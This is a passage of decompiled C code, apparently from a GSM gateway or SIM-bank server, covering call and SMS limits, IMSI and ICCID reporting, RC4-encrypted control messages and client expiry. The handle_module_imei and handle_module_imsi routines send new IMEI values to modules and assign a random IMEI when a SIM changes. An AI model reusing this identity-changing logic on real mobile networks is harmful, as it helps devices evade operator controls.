      *(int *)(iVar8 + 0x7c) = iVar1;
      if (*(int *)(iVar8 + 0x98) != 0) {
        *(int *)(*(int *)(iVar8 + 0x98) + 0x1c) = iVar2;
        *(int *)(*(int *)(iVar8 + 0x98) + 0x20) = iVar3;
      }
      if (iVar2 == -1) {
        local_3c = -1;
      }
      else {
        local_3c = iVar2 / 0x3c;
      }
      if (iVar1 == -1) {
        local_38 = -1;
      }
      else {
        local_38 = iVar1 / 0x3c;
      }
      send_dev_called_time
                (*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(iVar8 + 0x28),local_38,local_3c,
                 iVar3,uVar4,uVar5,uVar6);
      if (*(int *)(param_1 + 0x24) != 0) {
        write_log(*(undefined4 *)(iVar8 + 0x28),iVar1);
      }
      if ((iVar1 == 0) || ((*(int *)(iVar8 + 0x98) != 0 && ((iVar2 == 0 || (iVar3 == 0)))))) {
        cli_expiry(iVar7);
        cli_expiry(iVar8);
      }
    }
  }
  return;
}



/* FUNCTION handle_module_sms_limit @ 0805a67f */

void handle_module_sms_limit(int param_1,undefined4 param_2,int param_3)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  
  iVar3 = search_exist_id(*(undefined4 *)(param_1 + 8),param_2);
  if (iVar3 != 0) {
    iVar4 = md5cmp(*(undefined4 *)(iVar3 + 0x54),param_3);
    if ((iVar4 == 0) && (*(int *)(iVar3 + 0x60) != 0)) {
      iVar4 = *(int *)(iVar3 + 0x60);
      iVar1 = *(int *)(param_3 + 0x20);
      iVar2 = *(int *)(param_3 + 0x24);
      iVar5 = get_dev(param_1,*(undefined4 *)(iVar4 + 0x28),1);
      if (iVar5 != 0) {
        *(int *)(iVar5 + 0x28) = iVar1;
      }
      *(int *)(iVar4 + 0x84) = iVar1;
      if (*(int *)(iVar4 + 0x98) != 0) {
        *(int *)(*(int *)(iVar4 + 0x98) + 0x28) = iVar2;
      }
      send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(iVar4 + 0x28),iVar1,iVar2);
      if ((iVar1 == 0) || ((*(int *)(iVar4 + 0x98) != 0 && (iVar2 == 0)))) {
        cli_expiry(iVar3);
        cli_expiry(iVar4);
      }
    }
  }
  return;
}



/* FUNCTION handle_module_log @ 0805a7b6 */

void handle_module_log(int param_1,undefined4 param_2,int param_3,undefined4 param_4,int param_5)

{
  int iVar1;
  int iVar2;
  undefined4 local_18;
  
  iVar1 = search_exist_id(*(undefined4 *)(param_1 + 8),param_2);
  if (iVar1 != 0) {
    iVar2 = md5cmp(*(undefined4 *)(iVar1 + 0x54),param_3);
    if ((iVar2 == 0) &&
       (((*(int *)(iVar1 + 0x60) != 0 || (*(char *)(iVar1 + 0xb2) != '\0')) &&
        (*(int *)(iVar1 + 0xa8) != param_5)))) {
      *(int *)(iVar1 + 0xa8) = param_5;
      if (*(int *)(iVar1 + 0x60) == 0) {
        local_18 = 0;
      }
      else {
        local_18 = *(undefined4 *)(*(int *)(iVar1 + 0x60) + 0x28);
      }
      send_sys_state(*(undefined4 *)(param_1 + 0x14),*(undefined2 *)(iVar1 + 0x2c),local_18,
                     *(undefined4 *)(iVar1 + 0x28),param_3 + 0x20);
      start_timer(*(undefined4 *)(iVar1 + 4),0xffffffff);
    }
  }
  return;
}



/* FUNCTION send_module_utils_to_svr @ 0805a8b5 */

void send_module_utils_to_svr
               (int param_1,undefined4 param_2,int param_3,int param_4,undefined1 param_5)

{
  int iVar1;
  int iVar2;
  
  iVar1 = search_exist_id(*(undefined4 *)(param_1 + 8),param_2);
  if (iVar1 != 0) {
    iVar2 = md5cmp(*(undefined4 *)(iVar1 + 0x54),param_3);
    if (iVar2 == 0) {
      *(undefined1 *)(param_4 + param_3) = 0;
      send_module_utils(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(iVar1 + 0x28),param_3 + 0x20
                        ,param_5);
    }
  }
  return;
}



/* FUNCTION handle_module_imei @ 0805a940 */

void handle_module_imei(int param_1,undefined4 param_2,int param_3,undefined4 param_4,int param_5)

{
  char cVar1;
  int iVar2;
  uint uVar3;
  char *pcVar4;
  char local_9c [128];
  char *local_1c;
  int *local_18;
  int local_14;
  
  local_1c = (char *)(param_3 + 0x20);
  local_18 = (int *)0x0;
  local_18 = (int *)search_exist_id(*(undefined4 *)(param_1 + 8),param_2);
  if ((local_18 != (int *)0x0) && (iVar2 = md5cmp(local_18[0x15],param_3), iVar2 == 0)) {
    if (((char)local_18[0x29] == '\x02') && (local_18[0x18] != 0)) {
      if (local_18[0x2a] == param_5) {
        return;
      }
      local_18[0x2a] = param_5;
      local_14 = local_18[0x18];
      if (('\0' < *(char *)((int)local_18 + 0xb1)) && (*(int *)(local_14 + 0x58) != 0)) {
        uVar3 = 0xffffffff;
        pcVar4 = *(char **)(local_14 + 0x58);
        do {
          if (uVar3 == 0) break;
          uVar3 = uVar3 - 1;
          cVar1 = *pcVar4;
          pcVar4 = pcVar4 + 1;
        } while (cVar1 != '\0');
        iVar2 = strncmp(*(char **)(local_14 + 0x58),local_1c,~uVar3 - 2);
        if (iVar2 != 0) {
          uVar3 = 0xffffffff;
          pcVar4 = *(char **)(local_14 + 0x58);
          do {
            if (uVar3 == 0) break;
            uVar3 = uVar3 - 1;
            cVar1 = *pcVar4;
            pcVar4 = pcVar4 + 1;
          } while (cVar1 != '\0');
          send_ctl_msg(local_18,0x2b,*(undefined4 *)(local_14 + 0x58),~uVar3 - 1,1);
          send_ctl_msg(local_18,0x28,0,0,1);
          *(char *)((int)local_18 + 0xb1) = *(char *)((int)local_18 + 0xb1) + -1;
        }
      }
      snprintf(local_9c,0x80,"s:%d Set IMEI=%s now=%s try=%d",param_5,*(char **)(local_14 + 0x58),
               local_1c,(int)*(char *)((int)local_18 + 0xb1));
      send_sys_state(*(undefined4 *)(*local_18 + 0x14),*(undefined2 *)(local_14 + 0x2c),
                     *(undefined4 *)(local_14 + 0x28),local_18[10],local_9c);
    }
    send_module_utils_to_svr(param_1,param_2,param_3,param_4,0x5c);
  }
  return;
}



/* FUNCTION handle_module_imsi @ 0805ab9d */

void handle_module_imsi(int param_1,undefined4 param_2,int param_3)

{
  char *__s2;
  char cVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  char *pcVar5;
  uint uVar6;
  
  iVar2 = search_exist_id(*(undefined4 *)(param_1 + 8),param_2);
  if (iVar2 == 0) {
    return;
  }
  iVar3 = md5cmp(*(undefined4 *)(iVar2 + 0x54),param_3);
  if (iVar3 != 0) {
    return;
  }
  if (*(char *)(iVar2 + 0xb3) != '\0') {
    return;
  }
  iVar3 = *(int *)(iVar2 + 0x60);
  if (iVar3 == 0) {
    return;
  }
  __s2 = (char *)(param_3 + 0x20);
  if (*(char *)(iVar2 + 0xa4) == '\x03') {
    if ((*(int *)(iVar3 + 0xac) == 0) || (iVar4 = strcmp(*(char **)(iVar3 + 0xac),__s2), iVar4 == 0)
       ) {
      if (*(int *)(iVar3 + 0xac) == 0) {
        pcVar5 = strdup(__s2);
        *(char **)(iVar3 + 0xac) = pcVar5;
      }
    }
    else {
      free(*(void **)(iVar3 + 0xac));
      pcVar5 = strdup(__s2);
      *(char **)(iVar3 + 0xac) = pcVar5;
      set_random_imei(param_1,iVar3);
      uVar6 = 0xffffffff;
      pcVar5 = *(char **)(iVar3 + 0x58);
      do {
        if (uVar6 == 0) break;
        uVar6 = uVar6 - 1;
        cVar1 = *pcVar5;
        pcVar5 = pcVar5 + 1;
      } while (cVar1 != '\0');
      send_ctl_msg(iVar2,0x2b,*(undefined4 *)(iVar3 + 0x58),~uVar6 - 1,1);
      send_ctl_msg(iVar2,0x28,0,0,1);
    }
  }
  iVar2 = get_dev(param_1,*(undefined4 *)(iVar3 + 0x28),1);
  if (iVar2 != 0) {
    if (*(int *)(iVar2 + 0x34) != 0) {
      free(*(void **)(iVar2 + 0x34));
    }
    pcVar5 = strdup(__s2);
    *(char **)(iVar2 + 0x34) = pcVar5;
  }
  send_sim_imsi(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(iVar3 + 0x28),__s2);
  return;
}



/* FUNCTION handle_module_smsid @ 0805ada6 */

void handle_module_smsid(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4
                        )

{
  send_module_utils_to_svr(param_1,param_2,param_3,param_4,0x5d);
  return;
}



/* FUNCTION handle_sim_imsi @ 0805add6 */

void handle_sim_imsi(int param_1,undefined4 param_2,int param_3)

{
  int iVar1;
  int iVar2;
  char *pcVar3;
  
  iVar1 = search_exist_id(*(undefined4 *)(param_1 + 4),param_2);
  if (iVar1 != 0) {
    iVar2 = md5cmp(*(undefined4 *)(iVar1 + 0x54),param_3);
    if (iVar2 == 0) {
      iVar2 = get_dev(param_1,*(undefined4 *)(iVar1 + 0x28),1);
      if (iVar2 != 0) {
        if (*(int *)(iVar2 + 0x34) != 0) {
          free(*(void **)(iVar2 + 0x34));
        }
        pcVar3 = strdup((char *)(param_3 + 0x20));
        *(char **)(iVar2 + 0x34) = pcVar3;
      }
      send_sim_imsi(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(iVar1 + 0x28),
                    (char *)(param_3 + 0x20));
    }
  }
  return;
}



/* FUNCTION handle_sim_iccid @ 0805ae9a */

void handle_sim_iccid(int param_1,undefined4 param_2,int param_3)

{
  int iVar1;
  char local_50 [64];
  int local_10;
  char *local_c;
  
  local_10 = 0;
  local_10 = search_exist_id(*(undefined4 *)(param_1 + 4),param_2);
  if (local_10 != 0) {
    iVar1 = md5cmp(*(undefined4 *)(local_10 + 0x54),param_3);
    if (iVar1 == 0) {
      local_c = (char *)(param_3 + 0x20);
      sprintf(local_50,"CCID %s",local_c);
      send_sys_state(*(undefined4 *)(param_1 + 0x14),*(undefined2 *)(local_10 + 0x2c),
                     *(undefined4 *)(local_10 + 0x28),0,local_50);
    }
  }
  return;
}



/* FUNCTION handle_msg @ 0805af3e */

void handle_msg(int param_1,undefined4 param_2,char param_3,void *param_4,size_t param_5)

{
  int iVar1;
  int iVar2;
  ssize_t sVar3;
  undefined4 local_24;
  
  if (param_3 == '\x01') {
    local_24 = *(undefined4 *)(param_1 + 4);
  }
  else {
    local_24 = *(undefined4 *)(param_1 + 8);
  }
  iVar1 = search_exist_id(local_24,param_2);
  if (((iVar1 != 0) && (*(int *)(iVar1 + 0x60) != 0)) &&
     (iVar2 = md5cmp(*(undefined4 *)(iVar1 + 0x54),param_4), iVar2 == 0)) {
    iVar2 = *(int *)(iVar1 + 0x60);
    *(undefined4 *)((int)param_4 + 4) = *(undefined4 *)(iVar2 + 0x28);
    if (*(int *)(iVar2 + 0x5c) != 0) {
      if (*(int *)(iVar2 + 0x38) == 1) {
        memmove((void *)((int)param_4 + 8),(void *)((int)param_4 + 4),param_5 - 4);
        param_5 = param_5 + 4;
        *(size_t *)((int)param_4 + 4) = param_5;
        *(undefined1 *)(param_5 + (int)param_4) = 0;
      }
      rc4_crypt(param_4,param_5,*(undefined4 *)(iVar2 + 0x5c));
    }
    if (*(int *)(iVar2 + 0x38) == 1) {
      sVar3 = send(*(int *)(iVar2 + 0x3c),param_4,param_5,0x40);
      if (sVar3 < 0) {
        logsyserr(0,"handle_msg","svr.c",0x415);
        if (*(int *)(iVar2 + 0x1c) == 0) {
          return;
        }
        start_timer(*(undefined4 *)(iVar2 + 0x1c),0xffffffff);
        return;
      }
      *(undefined4 *)(iVar2 + 0x78) = 0;
    }
    else {
      sVar3 = sendto(*(int *)(iVar2 + 0x3c),param_4,param_5,0x40,(sockaddr *)(iVar2 + 0x40),
                     *(socklen_t *)(iVar2 + 0x50));
      if (sVar3 < 0) {
        logsyserr(0,"handle_msg","svr.c",0x41d);
        dlog(0,"handle_msg","svr.c",0x41e,"cli%d fail",*(undefined4 *)(iVar1 + 0x28));
        *(int *)(param_1 + 0x20) = *(int *)(param_1 + 0x20) + -1;
        if (*(int *)(param_1 + 0x20) < 1) {
          reopen_sock(param_1,iVar2);
          return;
        }
      }
      else {
        *(undefined4 *)(param_1 + 0x20) = 0x32;
      }
    }
    start_timer(*(undefined4 *)(iVar1 + 4),0xffffffff);
  }
  return;
}



/* FUNCTION handle_dev_enable @ 0805b1ca */

void handle_dev_enable(int param_1,undefined4 param_2,undefined1 param_3,undefined4 param_4)

{
  int iVar1;
  
  iVar1 = dev_get_key(param_1,param_2,param_3);
  if (iVar1 != 0) {
    iVar1 = md5cmp(iVar1,param_4);
    if (iVar1 == 0) {
      iVar1 = get_dev(param_1,param_2,param_3);
      if (iVar1 != 0) {
        *(undefined1 *)(iVar1 + 0x10) = 0;
      }
      send_dev_state(*(undefined4 *)(param_1 + 0x14),param_2,param_3,0x2a);
    }
  }
  return;
}



/* FUNCTION handle_single_port_check @ 0805b260 */

void handle_single_port_check
               (int param_1,sockaddr *param_2,socklen_t param_3,void *param_4,size_t param_5,
               int param_6,int param_7,int param_8)

{
  ssize_t sVar1;
  
  if (param_8 == 0) {
    if ((param_7 != 0) && (*(int *)(param_1 + 0x28) != 0)) {
      rc4_crypt(param_4,param_5,*(undefined4 *)(param_1 + 0x28));
    }
    sVar1 = sendto(param_6,param_4,param_5,0x40,param_2,param_3);
    if (sVar1 < 0) {
      logsyserr(0,"handle_single_port_check","svr.c",0x43d);
    }
  }
  else {
    if ((param_7 != 0) && (*(int *)(param_1 + 0x28) != 0)) {
      memmove((void *)((int)param_4 + 8),(void *)((int)param_4 + 4),param_5 - 4);
      param_5 = param_5 + 4;
      *(size_t *)((int)param_4 + 4) = param_5;
      *(undefined1 *)(param_5 + (int)param_4) = 0;
      rc4_crypt(param_4,param_5,*(undefined4 *)(param_1 + 0x28));
    }
    sVar1 = send(param_6,param_4,param_5,0x40);
    if (sVar1 < 0) {
      logsyserr(0,"handle_single_port_check","svr.c",0x443);
    }
  }
  return;
}



/* FUNCTION send_ctl_msg @ 0805b3b6 */

void send_ctl_msg(int *param_1,undefined2 param_2,undefined1 *param_3,int param_4,undefined4 param_5
                 )

{
  ssize_t sVar1;
  int iVar2;
  undefined1 *puVar3;
  size_t local_9c;
  undefined4 local_94;
  size_t local_90;
  undefined2 local_8c [2];
  undefined1 auStack_88 [116];
  int local_14;
  
  memset(&local_94,0,0x80);
  local_94 = 0x43215678;
  local_90 = param_1[10];
  local_9c = 0xc;
  if ((param_3 != (undefined1 *)0x0) && (param_4 != 0)) {
    puVar3 = auStack_88;
    for (iVar2 = param_4; iVar2 != 0; iVar2 = iVar2 + -1) {
      *puVar3 = *param_3;
      param_3 = param_3 + 1;
      puVar3 = puVar3 + 1;
    }
    local_9c = param_4 + 0xc;
  }
  local_8c[0] = param_2;
  if (param_1[0x17] != 0) {
    if (param_1[0xe] == 1) {
      memmove(local_8c,&local_90,local_9c - 4);
      local_90 = local_9c + 4;
      *(undefined1 *)((int)local_8c + (local_9c - 4)) = 0;
      local_9c = local_9c + 4;
    }
    rc4_crypt(&local_94,local_9c,param_1[0x17]);
  }
  local_14 = *param_1;
  if (param_1[0xe] == 1) {
    sVar1 = send(param_1[0xf],&local_94,local_9c,0x40);
    if (sVar1 < 0) {
      logsyserr(0,"send_ctl_msg","svr.c",0x45e);
      if (param_1[7] != 0) {
        start_timer(param_1[7],0xffffffff);
      }
    }
    else {
      param_1[0x1e] = 0;
    }
  }
  else {
    sVar1 = sendto(param_1[0xf],&local_94,local_9c,0x40,(sockaddr *)(param_1 + 0x10),param_1[0x14]);
    if (sVar1 < 0) {
      logsyserr(0,"send_ctl_msg","svr.c",0x466);
      *(int *)(local_14 + 0x20) = *(int *)(local_14 + 0x20) + -1;
      if (*(int *)(local_14 + 0x20) < 1) {
        reopen_sock(local_14,param_1);
        return;
      }
    }
    else {
      *(undefined4 *)(local_14 + 0x20) = 0x32;
    }
    rsmsg_create(local_14,param_1,&local_94,local_9c,param_5);
  }
  return;
}



/* FUNCTION send_limit_time @ 0805b67c */

void send_limit_time(int *param_1,undefined2 param_2,undefined4 param_3,undefined4 param_4,
                    undefined4 param_5,undefined4 param_6,undefined4 param_7,undefined4 param_8,
                    undefined4 param_9,undefined4 param_10,undefined4 param_11)

{
  ssize_t sVar1;
  size_t local_98;
  undefined4 local_90;
  size_t local_8c;
  undefined2 local_88 [2];
  undefined4 local_84;
  undefined4 local_80;
  undefined4 local_7c;
  undefined4 local_78;
  undefined4 local_74;
  undefined4 local_70;
  undefined4 local_6c;
  undefined4 local_68;
  undefined1 uStack_60;
  int local_10;
  
  memset(&local_90,0,0x80);
  local_90 = 0x43215678;
  local_8c = param_1[10];
  local_84 = param_3;
  local_80 = param_4;
  local_7c = param_5;
  local_78 = param_6;
  local_74 = param_7;
  local_70 = param_8;
  local_6c = param_9;
  local_68 = param_10;
  local_98 = 0x2c;
  local_88[0] = param_2;
  if (param_1[0x17] != 0) {
    if (param_1[0xe] == 1) {
      memmove(local_88,&local_8c,0x28);
      local_98 = 0x30;
      uStack_60 = 0;
      local_8c = local_98;
    }
    rc4_crypt(&local_90,local_98,param_1[0x17]);
  }
  local_10 = *param_1;
  if (param_1[0xe] == 1) {
    sVar1 = send(param_1[0xf],&local_90,local_98,0x40);
    if (sVar1 < 0) {
      logsyserr(0,"send_limit_time","svr.c",0x48c);
      if (param_1[7] != 0) {
        start_timer(param_1[7],0xffffffff);
      }
    }
    else {
      param_1[0x1e] = 0;
    }
  }
  else {
    sVar1 = sendto(param_1[0xf],&local_90,local_98,0x40,(sockaddr *)(param_1 + 0x10),param_1[0x14]);
    if (sVar1 < 0) {
      logsyserr(0,"send_limit_time","svr.c",0x494);
      *(int *)(local_10 + 0x20) = *(int *)(local_10 + 0x20) + -1;
      if (*(int *)(local_10 + 0x20) < 1) {
        reopen_sock(local_10,param_1);
        return;
      }
    }
    else {
      *(undefined4 *)(local_10 + 0x20) = 0x32;
    }
    rsmsg_create(local_10,param_1,&local_90,local_98,param_11);
  }
  return;
}



/* FUNCTION send_limit_sms @ 0805b98f */

void send_limit_sms(int *param_1,undefined2 param_2,undefined4 param_3,undefined4 param_4,
                   undefined4 param_5)

{
  ssize_t sVar1;
  size_t local_98;
  undefined4 local_90;
  size_t local_8c;
  undefined2 local_88 [2];
  undefined4 local_84;
  undefined4 local_80;
  undefined1 uStack_78;
  int local_10;
  
  memset(&local_90,0,0x80);
  local_90 = 0x43215678;
  local_8c = param_1[10];
  local_84 = param_3;
  local_80 = param_4;
  local_98 = 0x14;
  local_88[0] = param_2;
  if (param_1[0x17] != 0) {
    if (param_1[0xe] == 1) {
      memmove(local_88,&local_8c,0x10);
      local_98 = 0x18;
      uStack_78 = 0;
      local_8c = local_98;
    }
    rc4_crypt(&local_90,local_98,param_1[0x17]);
  }
  local_10 = *param_1;
  if (param_1[0xe] == 1) {
    sVar1 = send(param_1[0xf],&local_90,local_98,0x40);
    if (sVar1 < 0) {
      logsyserr(0,"send_limit_sms","svr.c",0x4b5);
      if (param_1[7] != 0) {
        start_timer(param_1[7],0xffffffff);
      }
    }
    else {
      param_1[0x1e] = 0;
    }
  }
  else {
    sVar1 = sendto(param_1[0xf],&local_90,local_98,0x40,(sockaddr *)(param_1 + 0x10),param_1[0x14]);
    if (sVar1 < 0) {
      logsyserr(0,"send_limit_sms","svr.c",0x4bd);
      *(int *)(local_10 + 0x20) = *(int *)(local_10 + 0x20) + -1;
      if (*(int *)(local_10 + 0x20) < 1) {
        reopen_sock(local_10,param_1);
        return;
      }
    }
    else {
      *(undefined4 *)(local_10 + 0x20) = 0x32;
    }
    rsmsg_create(local_10,param_1,&local_90,local_98,param_5);
  }
  return;
}



/* FUNCTION pre_partner_clear @ 0805bc42 */

void pre_partner_clear(int param_1,int param_2)

{
  int iVar1;
  int local_c;
  
  for (local_c = datalist_first(*(undefined4 *)(param_1 + 8)); local_c != 0;
      local_c = datalist_next(local_c)) {
    iVar1 = datalist_itdata(local_c);
    if (((iVar1 != 0) && (*(short *)(iVar1 + 0x2c) == *(short *)(param_2 + 0x2c))) &&
       (*(int *)(iVar1 + 100) == param_2)) {
      *(undefined4 *)(iVar1 + 100) = 0;
    }
  }
  return;
}



/* FUNCTION client_expiry @ 0805bcad */

void client_expiry(int *param_1)

{
  int iVar1;
  int iVar2;
  int local_1c;
  int local_18;
  
  iVar1 = *param_1;
  if ((*(char *)((int)param_1 + 0x32) == '\x01') && ((char)param_1[0x29] == '\x03')) {
    iVar2 = get_dev(iVar1,param_1[10],1);
    if (*(int *)(iVar2 + 0x30) != 0) {
      free(*(void **)(iVar2 + 0x30));
    }
    *(undefined4 *)(iVar2 + 0x30) = 0;
  }
  if (*(char *)((int)param_1 + 0x32) == '\x02') {
    local_1c = param_1[10];
  }
  else {
    local_1c = 0;
  }
  if (*(char *)((int)param_1 + 0x32) == '\x01') {
    local_18 = param_1[10];
  }
  else {
    local_18 = 0;
  }
  send_sys_state(*(undefined4 *)(iVar1 + 0x14),(short)param_1[0xb],local_18,local_1c,"client_expiry"
                );
  cli_expiry(param_1);
  return;
}



/* FUNCTION cli_expiry @ 0805bd95 */

void cli_expiry(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int local_58;
  int local_54;
  int local_4c;
  int local_48;
  int local_40;
  int local_3c;
  int local_34;
  int local_30;
  int local_28;
  int local_24;
  undefined4 local_20;
  undefined4 local_1c;
  code *local_18;
  
  iVar1 = *param_1;
  iVar3 = param_1[0x18];
  iVar2 = get_group_by_id((short)param_1[0xb]);
  if (iVar2 != 0) {
    if (*(char *)((int)param_1 + 0x32) == '\x01') {
      *(int *)(iVar2 + 0x30) = *(int *)(iVar2 + 0x30) + -1;
    }
    else {
      *(int *)(iVar2 + 0x34) = *(int *)(iVar2 + 0x34) + -1;
    }
    if (*(int *)(iVar2 + 0x30) < 0) {
      *(undefined4 *)(iVar2 + 0x30) = 0;
    }
    if (*(int *)(iVar2 + 0x34) < 0) {
      *(undefined4 *)(iVar2 + 0x34) = 0;
    }
  }
  dlog(0,"cli_expiry","svr.c",0x4f0,"cli %d expiry",param_1[10]);
  if (*(char *)((int)param_1 + 0x32) == '\x02') {
    local_58 = param_1[10];
  }
  else {
    local_58 = 0;
  }
  if (*(char *)((int)param_1 + 0x32) == '\x01') {
    local_54 = param_1[10];
  }
  else {
    local_54 = 0;
  }
  send_sys_state(*(undefined4 *)(iVar1 + 0x14),(short)param_1[0xb],local_54,local_58,"cli expiry");
  if ((*(char *)((int)param_1 + 0x32) == '\x01') && (local_scheduler != 0)) {
    set_module_state(param_1[10],&DAT_0806a902);
    set_binding_info(param_1[10],0);
    set_sim_state(param_1[10],&DAT_0806a902);
  }
  if (iVar3 == 0) {
    if (*(char *)((int)param_1 + 0x32) == '\x01') {
      pre_partner_clear(iVar1,param_1);
    }
  }
  else {
    if (*(char *)(iVar3 + 0x32) == '\x02') {
      send_binding_state2(iVar3,0);
      send_dev_state(*(undefined4 *)(iVar1 + 0x14),*(undefined4 *)(iVar3 + 0x28),
                     *(undefined1 *)(iVar3 + 0x32),0x1e);
      send_dev_state(*(undefined4 *)(iVar1 + 0x14),*(undefined4 *)(iVar3 + 0x28),
                     *(undefined1 *)(iVar3 + 0x32),0x14);
      *(undefined1 *)(iVar3 + 0x33) = 0x14;
      *(undefined4 *)(iVar3 + 0x74) = 0x1e;
      *(undefined4 *)(iVar3 + 100) = 0;
    }
    else if ((*(char *)(iVar3 + 0x32) == '\x01') && (local_scheduler != 0)) {
      set_module_state(*(undefined4 *)(iVar3 + 0x28),&DAT_0806a902);
      set_binding_info(*(undefined4 *)(iVar3 + 0x28),0);
    }
    if (*(char *)((int)param_1 + 0x32) == '\x01') {
      local_4c = *(int *)(iVar3 + 0x28);
    }
    else {
      local_4c = param_1[10];
    }
    if (*(char *)((int)param_1 + 0x32) == '\x01') {
      local_48 = param_1[10];
    }
    else {
      local_48 = *(int *)(iVar3 + 0x28);
    }
    send_sys_state(*(undefined4 *)(iVar1 + 0x14),(short)param_1[0xb],local_48,local_4c,"operator ");
    if (*(char *)((int)param_1 + 0x32) == '\x01') {
      local_40 = *(int *)(iVar3 + 0x28);
    }
    else {
      local_40 = param_1[10];
    }
    if (*(char *)((int)param_1 + 0x32) == '\x01') {
      local_3c = param_1[10];
    }
    else {
      local_3c = *(int *)(iVar3 + 0x28);
    }
    send_sys_state(*(undefined4 *)(iVar1 + 0x14),(short)param_1[0xb],local_3c,local_40,"CSQ 0");
    if (*(char *)((int)param_1 + 0x32) == '\x01') {
      local_34 = *(int *)(iVar3 + 0x28);
    }
    else {
      local_34 = param_1[10];
    }
    if (*(char *)((int)param_1 + 0x32) == '\x01') {
      local_30 = param_1[10];
    }
    else {
      local_30 = *(int *)(iVar3 + 0x28);
    }
    send_sys_state(*(undefined4 *)(iVar1 + 0x14),(short)param_1[0xb],local_30,local_34,
                   "channel unbind");
    if (*(char *)((int)param_1 + 0x32) == '\x01') {
      local_28 = *(int *)(iVar3 + 0x28);
    }
    else {
      local_28 = param_1[10];
    }
    if (*(char *)((int)param_1 + 0x32) == '\x01') {
      local_24 = param_1[10];
    }
    else {
      local_24 = *(int *)(iVar3 + 0x28);
    }
    send_sys_state(*(undefined4 *)(iVar1 + 0x14),(short)param_1[0xb],local_24,local_28,"call done:0"
                  );
    if (*(char *)(iVar3 + 0x32) == '\x01') {
      *(undefined2 *)(iVar3 + 0x9c) = 0;
    }
    *(undefined4 *)(iVar3 + 0x68) = 0;
    *(undefined4 *)(iVar3 + 0x60) = 0;
  }
  if (*(char *)((int)param_1 + 0x32) == '\x02') {
    send_binding_state2(param_1,0);
    send_dev_state(*(undefined4 *)(iVar1 + 0x14),param_1[10],*(undefined1 *)((int)param_1 + 0x32),
                   0x1e);
    send_dev_state(*(undefined4 *)(iVar1 + 0x14),param_1[10],*(undefined1 *)((int)param_1 + 0x32),
                   0x14);
  }
  send_dev_state(*(undefined4 *)(iVar1 + 0x14),param_1[10],*(undefined1 *)((int)param_1 + 0x32),0xc)
  ;
  if (*(char *)((int)param_1 + 0x32) == '\x01') {
    local_20 = *(undefined4 *)(iVar1 + 4);
  }
  else {
    local_20 = *(undefined4 *)(iVar1 + 8);
  }
  datalist_remove_data(local_20,param_1);
  if (param_1[0xd] == 0) {
    if ((local_scheduler == 0) || (sche_mode != 1)) {
      scheduler(iVar1);
    }
    else {
      scheduler_fixed(iVar1);
    }
  }
  else {
    scheduler_fixed2(iVar1);
  }
  destroy_timer(param_1[1]);
  destroy_timer(param_1[3]);
  destroy_timer(param_1[4]);
  destroy_timer(param_1[5]);
  destroy_timer(param_1[6]);
  destroy_timer(param_1[9]);
  if (param_1[7] != 0) {
    destroy_timer(param_1[7]);
  }
  if (param_1[0x25] != 0) {
    destroy_timer(param_1[0x25]);
  }
  if (param_1[0x2d] != 0) {
    destroy_timer(param_1[0x2d]);
  }
  if (param_1[8] != 0) {
    destroy_timer(param_1[8]);
  }
  if (param_1[0x15] != 0) {
    free((void *)param_1[0x15]);
  }
  if (param_1[0x16] != 0) {
    free((void *)param_1[0x16]);
  }
  if (param_1[0x17] != 0) {
    free((void *)param_1[0x17]);
  }
  if (param_1[0xe] == 1) {
    if (*(char *)((int)param_1 + 0x32) == '\x01') {
      local_1c = *(undefined4 *)(iVar1 + 4);
    }
    else {
      local_1c = *(undefined4 *)(iVar1 + 8);
    }
    iVar3 = have_same_sock(local_1c,param_1);
    if (iVar3 == 0) {
      if (param_1[0x17] == 0) {
        local_18 = svr_tcp_callback;
      }
      else {
        local_18 = svr_tcp_callback_rc4;
      }
      unregister_sock(param_1[0xf],iVar1,local_18);
      close(param_1[0xf]);
    }
  }
  free(param_1);
  return;
}



/* FUNCTION tcp_sending_fail @ 0805c4d3 */

void tcp_sending_fail(int *param_1)

{
  int iVar1;
  int local_1c;
  int local_18;
  
  stop_timer(param_1[7]);
  iVar1 = param_1[0x1e];
  param_1[0x1e] = iVar1 + 1;
  if (4 < iVar1) {
    if (*(char *)((int)param_1 + 0x32) == '\x02') {
      local_1c = param_1[10];
    }
    else {
      local_1c = 0;
    }
    if (*(char *)((int)param_1 + 0x32) == '\x01') {
      local_18 = param_1[10];
    }
    else {
      local_18 = 0;
    }
    send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],local_18,local_1c,
                   "tcp sending fail");
    cli_expiry(param_1);
  }
  return;
}



/* FUNCTION mission_expiry @ 0805c58b */

void mission_expiry(int *param_1)

{
  int *piVar1;
  int iVar2;
  int *local_48;
  int local_40;
  int local_3c;
  int local_34;
  int local_2c;
  int local_24;
  int local_20;
  int local_1c;
  
  stop_timer(param_1[3]);
  send_ctl_msg(param_1,0x29,0,0,1);
  if (*(char *)((int)param_1 + 0x33) == '\x15') {
    set_timer_interval(param_1[3],10000);
    start_timer(param_1[3],0xffffffff);
  }
  else {
    piVar1 = (int *)param_1[0x18];
    iVar2 = get_group_by_id((short)param_1[0xb]);
    if (piVar1 != (int *)0x0) {
      if (*(char *)((int)param_1 + 0x32) == '\x01') {
        local_48 = piVar1;
      }
      else {
        local_48 = param_1;
      }
      send_binding_state2(local_48,0);
      send_dev_state(*(undefined4 *)(*param_1 + 0x14),param_1[10],
                     *(undefined1 *)((int)param_1 + 0x32),0x1e);
      send_dev_state(*(undefined4 *)(*param_1 + 0x14),param_1[10],
                     *(undefined1 *)((int)param_1 + 0x32),0x14);
      if (*(char *)((int)param_1 + 0x32) == '\x01') {
        local_40 = piVar1[10];
      }
      else {
        local_40 = param_1[10];
      }
      if (*(char *)((int)param_1 + 0x32) == '\x01') {
        local_3c = param_1[10];
      }
      else {
        local_3c = piVar1[10];
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],local_3c,local_40,
                     "channel unbind");
      if (*(char *)((int)param_1 + 0x32) == '\x01') {
        local_34 = piVar1[10];
      }
      else {
        local_34 = param_1[10];
      }
